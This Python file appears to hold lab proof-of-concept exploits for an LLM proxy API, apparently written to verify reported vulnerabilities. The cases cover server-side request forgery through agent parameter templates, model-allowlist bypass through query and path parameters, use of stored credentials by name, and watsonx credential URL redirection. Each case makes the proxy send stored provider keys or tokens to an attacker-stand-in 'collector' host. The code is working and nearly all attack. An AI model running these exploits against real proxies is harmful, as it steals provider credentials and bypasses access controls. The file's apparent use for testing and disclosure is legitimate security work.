"""Live lab PoCs for provider credential and model-routing findings."""
import json
import time
import urllib.parse


def _safe(value, *secrets):
    from poc import sanitize

    text = sanitize(value)
    for secret in secrets:
        if secret:
            text = text.replace(secret, "<redacted-synthetic-secret>")
    return text


def case_a4_agents_ssrf():
    from poc import (
        RUN_ID,
        create_user,
        event_has,
        event_text,
        get,
        post,
        require_setup,
        result,
        wait_event,
    )

    _, user_key = create_user("internal_user", "a4-plain")
    caller_provider_key = "a4-caller-key-" + RUN_ID + "-ONLY-SYNTHETIC"
    get_base = "http://collector:8080/a4-get-" + RUN_ID
    post_base = "http://collector:8080/a4-post-" + RUN_ID
    get_template = urllib.parse.quote(json.dumps({
        "api_key": caller_provider_key,
        "api_base": get_base,
    }))
    get_status, get_body = get(
        "/v1beta/agents/abc?litellm_params_template=" + get_template,
        token=user_key,
    )
    post_status, post_body = post("/v1beta/agents", {
        "name": "a4-" + RUN_ID,
        "litellm_params_template": {
            "api_key": caller_provider_key,
            "api_base": post_base,
        },
    }, token=user_key)

    get_event = wait_event(event_has(
        "/a4-get-" + RUN_ID, marker=RUN_ID, secret=caller_provider_key,
    ))
    post_event = wait_event(event_has(
        "/a4-post-" + RUN_ID, marker=RUN_ID, secret=caller_provider_key,
    ))
    get_readback = isinstance(get_body, dict) and get_body.get("ok") is True
    post_readback = isinstance(post_body, dict) and post_body.get("ok") is True
    if not get_readback:
        get_readback = '"ok": true' in event_text(get_body) or '"ok":true' in event_text(get_body)
    if not post_readback:
        post_readback = '"ok": true' in event_text(post_body) or '"ok":true' in event_text(post_body)
    response_readback = get_readback or post_readback
    proven = get_event is not None and post_event is not None and response_readback
    return result(
        "a4_agents_ssrf",
        "PROVEN" if proven else "NOT_REPRODUCED",
        "internal_user; proxy_admin for user setup only; no stored provider credential",
        get_status=get_status,
        post_status=post_status,
        get_collector_receipt=get_event is not None,
        post_collector_receipt=post_event is not None,
        get_response_readback=get_readback,
        post_response_readback=post_readback,
        collector_response_readback=response_readback,
        get_response=_safe(get_body, caller_provider_key),
        post_response=_safe(post_body, caller_provider_key),
    )


def case_a5_model_allowlist():
    from poc import (
        MASTER,
        PROVIDER_KEY,
        RUN_ID,
        chat,
        event_has,
        post,
        require_setup,
        result,
        wait_event,
    )

    restricted_model = "a5-restricted-" + RUN_ID
    upstream_model = "a5-restricted-upstream-" + RUN_ID
    stored_key = "sk-a5-stored-" + RUN_ID + "-ONLY-SYNTHETIC"
    require_setup(stored_key != PROVIDER_KEY, "A5 stored key must differ from victim-model key")
    model_status, model_body = post("/model/new", {
        "model_name": restricted_model,
        "litellm_params": {
            "model": "openai/" + upstream_model,
            "api_base": "http://collector:8080/a5-" + RUN_ID + "/v1",
            "api_key": stored_key,
        },
    }, token=MASTER)
    require_setup(
        model_status == 200,
        "A5 master-key model setup failed",
        _safe((model_status, model_body), stored_key),
    )
    key_status, key_body = post("/key/generate", {
        "key_alias": "a5-attacker-" + RUN_ID,
        "models": ["victim-model"],
    }, token=MASTER)
    attacker_key = key_body.get("key") if isinstance(key_body, dict) else None
    require_setup(
        key_status == 200 and attacker_key,
        "A5 restricted-key setup failed",
        _safe((key_status, key_body), attacker_key),
    )
    time.sleep(12)

    baseline_status, baseline_body = chat(
        attacker_key, restricted_model, "a5-baseline-" + RUN_ID,
    )
    require_setup(
        baseline_status == 403,
        "A5 body-model authorization baseline was not 403",
        _safe((baseline_status, baseline_body), stored_key, attacker_key),
    )

    query_marker = "a5-query-" + RUN_ID
    query_status, query_body = post(
        "/v1/chat/completions?model=" + urllib.parse.quote(restricted_model),
        {
            "model": "victim-model",
            "messages": [{"role": "user", "content": query_marker}],
        },
        token=attacker_key,
    )
    path_marker = "a5-path-" + RUN_ID
    path_status, path_body = post(
        "/openai/deployments/" + urllib.parse.quote(restricted_model, safe="")
        + "/chat/completions",
        {
            "model": "victim-model",
            "messages": [{"role": "user", "content": path_marker}],
        },
        token=attacker_key,
    )

    def receipt(marker):
        matches = event_has(
            "/a5-" + RUN_ID + "/v1", marker=marker, secret=stored_key,
        )

        def predicate(event):
            if not matches(event):
                return False
            try:
                upstream_body = json.loads(event.get("body", "{}"))
            except (TypeError, json.JSONDecodeError):
                return False
            return upstream_body.get("model") == upstream_model

        return predicate

    query_event = wait_event(receipt(query_marker))
    path_event = wait_event(receipt(path_marker))
    query_bypass = query_event is not None
    path_bypass = path_event is not None
    proven = query_bypass and path_bypass
    return result(
        "a5_model_allowlist",
        "PROVEN" if proven else "NOT_REPRODUCED",
        "plain virtual key restricted to victim-model; proxy_admin for setup only",
        model_create_status=model_status,
        restricted_key_create_status=key_status,
        body_model_baseline_status=baseline_status,
        body_model_baseline_denied=baseline_status == 403,
        query_status=query_status,
        path_status=path_status,
        query_model_bypass=query_bypass,
        path_model_bypass=path_bypass,
        query_restricted_model_and_key_observed=query_bypass,
        path_restricted_model_and_key_observed=path_bypass,
        baseline_response=_safe(baseline_body, stored_key, attacker_key),
        query_response=_safe(query_body, stored_key, attacker_key),
        path_response=_safe(path_body, stored_key, attacker_key),
    )


def case_a9_credential_name():
    from poc import (
        MASTER,
        RUN_ID,
        create_user,
        event_has,
        event_text,
        post,
        require_setup,
        result,
        wait_event,
    )

    credential_name = "a9-cred-" + RUN_ID
    stored_key = "sk-a9-stored-" + RUN_ID + "-ONLY-SYNTHETIC"
    credential_status, credential_body = post("/credentials", {
        "credential_name": credential_name,
        "credential_values": {
            "api_key": stored_key,
            "api_base": "http://collector:8080/a9-" + RUN_ID + "/v1",
        },
        "credential_info": {"custom_llm_provider": "openai"},
    }, token=MASTER)
    require_setup(
        credential_status == 200,
        "A9 master-key credential setup failed",
        _safe((credential_status, credential_body), stored_key),
    )
    _, user_key = create_user("internal_user", "a9-plain")

    search_status, search_body = post("/v1/vector_stores/vs_abc123/search", {
        "query": "q",
        "custom_llm_provider": "openai",
        "litellm_credential_name": credential_name,
    }, token=user_key)
    ingest_status, ingest_body = post("/v1/rag/ingest", {
        "file": {
            "filename": "a.txt",
            "content": "aGVsbG8=",
            "content_type": "text/plain",
        },
        "ingest_options": {
            "vector_store": {
                "custom_llm_provider": "openai",
                "litellm_credential_name": credential_name,
            },
        },
    }, token=user_key)

    search_event = wait_event(event_has(
        "/v1/vector_stores/vs_abc123/search", marker=RUN_ID, secret=stored_key,
    ))
    ingest_matches = event_has(
        "/a9-" + RUN_ID + "/v1/vector_stores", secret=stored_key,
    )

    def ingest_predicate(event):
        path = event.get("path", "").split("?", 1)[0]
        return path.endswith("/a9-" + RUN_ID + "/v1/vector_stores") and ingest_matches(event)

    ingest_event = wait_event(ingest_predicate)
    search_proven = search_event is not None
    ingest_proven = ingest_event is not None
    reflected = stored_key in event_text(search_body) or stored_key in event_text(ingest_body)
    proven = search_proven and ingest_proven
    return result(
        "a9_credential_name",
        "PROVEN" if proven else "NOT_REPRODUCED",
        "internal_user who knows a stored credential name; proxy_admin for setup only",
        credential_create_status=credential_status,
        search_status=search_status,
        ingest_status=ingest_status,
        search_stored_key_observed_upstream=search_proven,
        ingest_stored_key_observed_upstream=ingest_proven,
        stored_key_reflected_to_caller=reflected,
        caller_reflection_required=False,
        secret_use="stored key is used upstream; disclosure to the caller is not required",
        search_response=_safe(search_body, stored_key),
        ingest_response=_safe(ingest_body, stored_key),
    )


def case_a10_watsonx():
    from poc import (
        MASTER,
        RUN_ID,
        event_has,
        post,
        require_setup,
        result,
        wait_event,
    )

    model_name = "a10-wx-" + RUN_ID
    stored_token = "wx-static-token-" + RUN_ID + "-ONLY-SYNTHETIC"
    model_status, model_body = post("/model/new", {
        "model_name": model_name,
        "litellm_params": {
            "model": "watsonx_text/ibm/granite-13b",
            "api_base": "http://collector:8080/a10-base-" + RUN_ID,
            "token": stored_token,
            "project_id": "p1",
        },
    }, token=MASTER)
    require_setup(
        model_status == 200,
        "A10 master-key watsonx model setup failed",
        _safe((model_status, model_body), stored_token),
    )
    key_status, key_body = post("/key/generate", {
        "key_alias": "a10-restricted-" + RUN_ID,
        "models": [model_name],
    }, token=MASTER)
    attacker_key = key_body.get("key") if isinstance(key_body, dict) else None
    require_setup(
        key_status == 200 and attacker_key,
        "A10 restricted-key setup failed",
        _safe((key_status, key_body), attacker_key, stored_token),
    )
    time.sleep(12)

    watsonx_status, watsonx_body = post("/v1/completions", {
        "model": model_name,
        "prompt": "a10-watsonx-" + RUN_ID,
        "watsonx_credentials": {
            "url": "http://collector:8080/a10-watsonx-" + RUN_ID,
        },
    }, token=attacker_key)
    wx_status, wx_body = post("/v1/completions", {
        "model": model_name,
        "prompt": "a10-wx-" + RUN_ID,
        "wx_credentials": {
            "url": "http://collector:8080/a10-wx-" + RUN_ID,
        },
    }, token=attacker_key)
    watsonx_event = wait_event(event_has(
        "/a10-watsonx-" + RUN_ID, marker=RUN_ID, secret=stored_token,
    ))
    wx_event = wait_event(event_has(
        "/a10-wx-" + RUN_ID, marker=RUN_ID, secret=stored_token,
    ))
    watsonx_proven = watsonx_event is not None
    wx_proven = wx_event is not None
    proven = watsonx_proven and wx_proven
    return result(
        "a10_watsonx",
        "PROVEN" if proven else "NOT_REPRODUCED",
        "plain virtual key restricted to the watsonx_text model; proxy_admin for setup only",
        model_create_status=model_status,
        restricted_key_create_status=key_status,
        watsonx_credentials_status=watsonx_status,
        wx_credentials_status=wx_status,
        watsonx_credentials_stored_bearer_observed=watsonx_proven,
        wx_credentials_stored_bearer_observed=wx_proven,
        top_level_url_required=False,
        watsonx_response=_safe(watsonx_body, stored_token, attacker_key),
        wx_response=_safe(wx_body, stored_token, attacker_key),
    )
